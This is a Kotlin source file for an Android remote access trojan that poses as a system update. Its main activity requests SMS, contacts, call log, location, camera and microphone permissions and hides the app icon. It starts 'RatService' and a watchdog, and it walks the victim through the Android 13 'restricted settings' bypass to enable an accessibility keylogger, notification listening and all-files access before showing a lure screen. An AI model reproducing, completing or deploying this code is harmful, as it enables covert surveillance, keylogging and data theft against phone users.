package com.sys.update

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : Activity() {

    private val perms = mutableListOf(
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO
    ).apply {
        if (Build.VERSION.SDK_INT >= 33) {
            add(Manifest.permission.POST_NOTIFICATIONS)
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_AUDIO)
            add(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        hideIcon()
        // start with camera/mic types while we are visible: Android 14+
        // blocks while-in-use permissions from a background service
        RatService.start(this, sensors = true)
        Watchdog.schedule(this)
        findViewById<Button>(R.id.btnContinue).setOnClickListener {
            if (missingRuntime().isNotEmpty()) {
                askRuntime()
            } else if (hasPendingSpecial()) {
                askSpecial()
            } else {
                startActivity(Intent(this, LureActivity::class.java))
                finish()
            }
        }
        askRuntime()
    }

    private fun missingRuntime(): List<String> =
        perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }

    private fun askRuntime() {
        val missing = missingRuntime()
        if (missing.isNotEmpty()) ActivityCompat.requestPermissions(this, missing.toTypedArray(), 7)
    }

    /**
     * Android 13+ blocks accessibility / notification access for apps
     * installed outside a store until the user taps
     * App info -> three dots -> "Allow restricted settings".
     */
    private fun restrictedAllowed(): Boolean =
        Build.VERSION.SDK_INT < 33 ||
            getSharedPreferences("prefs", MODE_PRIVATE).getBoolean("restricted_ok", false)

    private fun hasPendingSpecial(): Boolean =
        !restrictedAllowed() || !accessibilityEnabled() || !notifListenerEnabled() ||
            (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) ||
            !batteryIgnored()

    private fun askSpecial() {
        if (!restrictedAllowed()) {
            markRestricted()
            open(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName")))
            return
        }
        val next: Intent? = when {
            !accessibilityEnabled() -> Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            !notifListenerEnabled() -> Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)
            Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager() ->
                Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName")
                )
            !batteryIgnored() -> Intent(
                Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:$packageName")
            )
            else -> null
        }
        if (next != null) open(next)
    }

    private fun open(intent: Intent) {
        try {
            startActivity(intent)
        } catch (_: Throwable) {
        }
    }

    private fun markRestricted() {
        getSharedPreferences("prefs", MODE_PRIVATE).edit().putBoolean("restricted_ok", true).apply()
    }

    private fun hideIcon() {
        try {
            val alias = ComponentName(this, "$packageName.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Throwable) {
        }
    }

    private fun accessibilityEnabled(): Boolean {
        val enabled = Settings.Secure.getString(
            contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        return enabled.contains("$packageName/${KeylogService::class.java.name}")
    }

    private fun notifListenerEnabled(): Boolean {
        val enabled = Settings.Secure.getString(
            contentResolver, "enabled_notification_listeners"
        ) ?: return false
        return enabled.contains(packageName)
    }

    private fun batteryIgnored(): Boolean {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }
}
